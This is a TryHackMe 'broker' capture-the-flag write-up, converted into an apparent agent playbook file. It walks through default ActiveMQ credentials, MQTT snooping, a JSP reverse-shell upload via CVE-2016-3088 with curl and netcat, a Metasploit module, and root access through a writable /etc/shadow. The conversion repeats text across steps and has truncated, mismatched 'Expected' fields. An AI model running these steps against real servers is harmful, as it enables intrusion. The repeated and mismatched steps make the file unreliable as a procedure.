---
id: challenge-broker-cb2c97
name: broker
description: Welcome to my another writeup! In this TryHackMe broker room, you'll learn: MQTT (IoT), file permission misconfiguration and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [broker, xss, tryhackme]
tools: [curl, netcat, python, file, john, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-e384f61aa7da
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# broker

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-e384f61aa7da.json` (`TECH-B7A7A292AFA67F02`)
**Source validation:** `imported`

## When to use

- broker
- xss
- TryHackMe

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 4 ports are opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu 1883 | MQTT 8161 | Jetty 7.6.9.v20130131 33113 | Unknown

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 4c75a07b4387704f7016d23cc4c5a4e9 (RSA) | ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC0E0J6enJ0afxy700qSiIX5MtF1OnZao36BxMDHd4z3X/fbRQc3WO

### 2. HTTP on Port 8161

Adding a new host to /etc/hosts: Home page: In here, we see it's an Apache ActiveMQ! Hmm... What is Apache ActiveMQ? In their official page, it says it's an open source Java-based message broker: Now, in the home page, we can manage ActiveMQ broker: However, it require HTTP basic authentication. In Apache ActiveMQ's documentation, the default credentials are admin:admin: Let's try it: We successfully accessed to the admin panel! We also can see the version of this machine's Apache ActiveMQ: Let' Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# echo "$RHOSTS broker.thm" >> /etc/hosts

**Expected:** we see it's an Apache ActiveMQ! Hmm.

### 3. HTTP on Port 8161 (command 2)

Adding a new host to /etc/hosts: Home page: In here, we see it's an Apache ActiveMQ! Hmm... What is Apache ActiveMQ? In their official page, it says it's an open source Java-based message broker: Now, in the home page, we can manage ActiveMQ broker: However, it require HTTP basic authentication. In Apache ActiveMQ's documentation, the default credentials are admin:admin: Let's try it: We successfully accessed to the admin panel! We also can see the version of this machine's Apache ActiveMQ: Let' Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# searchsploit activemq ---------------------------------------------------------------------------------- --------------------------------- Exploit Title | Path ---------------------------------------------------------------------------------- --------------------------------- ActiveMQ < 5.14.0 - Web Shell Upload (Metasploit) | java/remote/42283.rb Apache ActiveMQ 5.11.1/5.13.2 - Directory Traversal / Command Execution | windows/re

**Expected:** we see it's an Apache ActiveMQ! Hmm.

### 4. HTTP on Port 8161 (command 3)

Adding a new host to /etc/hosts: Home page: In here, we see it's an Apache ActiveMQ! Hmm... What is Apache ActiveMQ? In their official page, it says it's an open source Java-based message broker: Now, in the home page, we can manage ActiveMQ broker: However, it require HTTP basic authentication. In Apache ActiveMQ's documentation, the default credentials are admin:admin: Let's try it: We successfully accessed to the admin panel! We also can see the version of this machine's Apache ActiveMQ: Let' Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# mosquitto_sub -h 'broker.thm' -t 'secret_chat' -V mqttv31 Paul: Hey, have you played the videogame 'Hacknet' yet? Max: Yeah, honestly that's the one game that got me into hacking, since I wanted to know how hacking is 'for real', you know? ;) Paul: Sounds awesome, I will totally try it out then ^^ Max: Nice! Gotta go now, the boss will kill us if he sees us chatting here at work. This broker is not meant to be used like that lol. 

**Expected:** we see it's an Apache ActiveMQ! Hmm.

### 5. 1. Manually

Now, we can mirror the 42283.rb exploit: We now know the exact CVE number of this vulnerability: CVE-2016-3088. Let's google that: This vulnerability allows remote attackers to upload and execute arbitrary files via an HTTP PUT followed by an HTTP MOVE request. I also found a Medium blog from Knownsec 404 Team that talks about this vulnerability: That being said, we can upload a JSP webshell to the fileserver. Create a JSP webshell: Remeber change the shell to /bin/bash: Upload the webshell via

```bash
Process proc = rt.exec("/bin/bash");
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# searchsploit -m 42283 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# cat 42283.rb | grep 'CVE' [ 'CVE', '2016-3088' ], [ 'URL', 'http://activemq.apache.org/security-advisories.data/CVE-2016-3088-announcement.txt' ] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# cp /usr/share/webshells/jsp/jsp-reverse.jsp . ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# nc -lnvp 443 listening on [any] 443 ... ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# nc -lnvp 4

### 6. 1. Manually (command 2)

Now, we can mirror the 42283.rb exploit: We now know the exact CVE number of this vulnerability: CVE-2016-3088. Let's google that: This vulnerability allows remote attackers to upload and execute arbitrary files via an HTTP PUT followed by an HTTP MOVE request. I also found a Medium blog from Knownsec 404 Team that talks about this vulnerability: That being said, we can upload a JSP webshell to the fileserver. Create a JSP webshell: Remeber change the shell to /bin/bash: Upload the webshell via Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# curl -vv -X PUT http://admin:admin@broker.thm:8161/fileserver/exploit.jsp -F "file=@jsp-reverse.jsp" * Trying {target_ip}:8161... * Connected to broker.thm ({target_ip}) port 8161 (#0) * Server auth using Basic with user 'admin' > PUT /fileserver/exploit.jsp HTTP/1.1 > Host: broker.thm:8161 > Authorization=<REDACTED_SECRET> YWRtaW46YWRtaW4= > User-Agent: curl/7.86.0 > Accept: */* > Content-Length: 2665 > Content-Type: multipart/for

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# searchsploit -m 42283 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# cat 42283.rb | grep 'CVE' [ 'CVE', '2016-3088' ], [ 'URL', 'http://activemq.apache.org/security-advisories.data/CVE-2016-3088-announcement.txt' ] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# cp /usr/share/webshells/jsp/jsp-reverse.jsp . ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# nc -lnvp 443 listening on [any] 443 ... ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# nc -lnvp 4

### 7. 1. Manually (command 3)

Now, we can mirror the 42283.rb exploit: We now know the exact CVE number of this vulnerability: CVE-2016-3088. Let's google that: This vulnerability allows remote attackers to upload and execute arbitrary files via an HTTP PUT followed by an HTTP MOVE request. I also found a Medium blog from Knownsec 404 Team that talks about this vulnerability: That being said, we can upload a JSP webshell to the fileserver. Create a JSP webshell: Remeber change the shell to /bin/bash: Upload the webshell via Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# curl -vv -X PUT 'http://admin:admin@broker.thm:8161/fileserver/leak/%20/%20' * Trying {target_ip}:8161... * Connected to broker.thm ({target_ip}) port 8161 (#0) * Server auth using Basic with user 'admin' > PUT /fileserver/leak/%20/%20 HTTP/1.1 > Host: broker.thm:8161 > Authorization=<REDACTED_SECRET> YWRtaW46YWRtaW4= > User-Agent: curl/7.86.0 > Accept: */* > * Mark bundle as not supporting multiuse < HTTP/1.1 500 /opt/apache-activ

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# searchsploit -m 42283 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# cat 42283.rb | grep 'CVE' [ 'CVE', '2016-3088' ], [ 'URL', 'http://activemq.apache.org/security-advisories.data/CVE-2016-3088-announcement.txt' ] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# cp /usr/share/webshells/jsp/jsp-reverse.jsp . ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# nc -lnvp 443 listening on [any] 443 ... ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# nc -lnvp 4

### 8. 2. MetaSploit

Let's fire up MetaSploit and run the exploit: Nice! We got a shell! Upgrade meterpreter shell: I'm user activemq! flag.txt: Documented artifact: msf6 exploit(multi/http/apache_activemq_upload_jsp) > info Name: ActiveMQ web shell upload Module: exploit/multi/http/apache_activemq_upload_jsp Platform: Java, Linux, Windows Arch: Privileged: Yes License: Metasploit Framework License (BSD) Rank: Excellent Disclosed: 2016-06-01 Provided by: Ian Anderson Hillary Benson Available targets: Id Name -- ---- 0 Java Universal 1 Linux 2 Windows Check supported: No Basic options: Name Current Setting Required Description ---- --------------- -------- ----------- AutoCleanup true no Remove web shells after callback is received BasicAuthPass admin yes The password for the specified username BasicAuthUser admin yes The username to authenticate as JSP no JSP name to use, excluding the .jsp extension (default: rando m) Proxies no A proxy chain of format type:host:port[,type:host:port][...] RHOSTS yes The

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# msfconsole [...] msf6 > search ActiveMQ Matching Modules ================ # Name Disclosure Date Rank Check Description - ---- --------------- ---- ----- ----------- 0 exploit/multi/http/apache_activemq_upload_jsp 2016-06-01 excellent No ActiveMQ web shell upload 1 exploit/windows/http/apache_activemq_traversal_upload 2015-08-19 excellent Yes Apache ActiveMQ 5.x-5.11.1 Directory Traversal Shell Upload 2 auxiliary/scanner/http/apache_activemq_traversal 

### 9. 2. MetaSploit (command 2)

Let's fire up MetaSploit and run the exploit: Nice! We got a shell! Upgrade meterpreter shell: I'm user activemq! flag.txt: Documented artifact: activemq@activemq:/opt/apache-activemq-5.9.0$ cat /opt/apache-activemq-5.9.0/flag.txt <REDACTED_FLAG>

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/broker] └─# msfconsole [...] msf6 > search ActiveMQ Matching Modules ================ # Name Disclosure Date Rank Check Description - ---- --------------- ---- ----- ----------- 0 exploit/multi/http/apache_activemq_upload_jsp 2016-06-01 excellent No ActiveMQ web shell upload 1 exploit/windows/http/apache_activemq_traversal_upload 2015-08-19 excellent Yes Apache ActiveMQ 5.x-5.11.1 Directory Traversal Shell Upload 2 auxiliary/scanner/http/apache_activemq_traversal 

### 10. 1. activemq to root

In the hostname -I second IP address, it's clear that our current shell is inside a docker container (Default docker container IP range: {target_ip}/16). Also, in the / directory, we can see there is a .dockerenv file: Let's enumerate the machine! Check readable/writable /etc/shadow file: In here, we can see that the /etc/shadow file is world-readable/writable/executable! Let's read that! Now, we can try to crack root's password hash via john: But no luck. Luckly, the /etc/shadow is world-writabl

**Expected:** activemq@activemq:/opt/apache-activemq-5.9.0$ ls -lah / total 76K drwxr-xr-x 1 root root 4.0K Dec 26 2020 . drwxr-xr-x 1 root root 4.0K Dec 26 2020 .. -rwxr-xr-x 1 root root 0 Dec 26 2020 .dockerenv [...] ... activemq@activemq:/opt/apache-activemq-5.9.0$ ls -lah /etc/shadow -rwxrwxrwx 1 root shadow 768 Dec 25 2020 /etc/shadow ... activemq@activemq:/opt/apache-activemq-5.9.0$ cat /etc/shadow root:$6$p4QqejfFHI9${Redacted}.:18621:0:99999:7::: daemon:*:18605:0:99999:7::: bin:*:18605:0:99999:7::: sy

### 11. Rooted

root.txt: Documented artifact: bash-5.0# cat /root/root.txt <REDACTED_FLAG>

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
